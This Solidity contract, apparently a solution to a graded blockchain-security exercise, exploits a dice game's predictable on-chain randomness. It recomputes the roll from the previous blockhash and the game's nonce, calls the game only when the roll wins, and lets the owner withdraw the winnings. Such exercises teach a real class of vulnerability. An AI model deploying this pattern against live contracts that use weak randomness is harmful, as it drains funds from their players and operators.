pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);
    error WithdrawalFailed();

    DiceGame public immutable diceGame;
    uint256 private constant COST = 0.002 ether;

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    receive() external payable {}

    function riggedRoll() external {
        uint256 balance = address(this).balance;
        if (balance < COST) revert NotEnoughETH(COST, balance);

        // Both contracts see the same previous block and game nonce in this transaction.
        bytes32 previous = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(previous, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;
        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{value: COST}();
    }

    function withdraw(address payable to, uint256 amount) external onlyOwner {
        uint256 balance = address(this).balance;
        if (amount > balance) revert InsufficientBalance(amount, balance);

        (bool sent, ) = to.call{value: amount}("");
        if (!sent) revert WithdrawalFailed();
    }
}
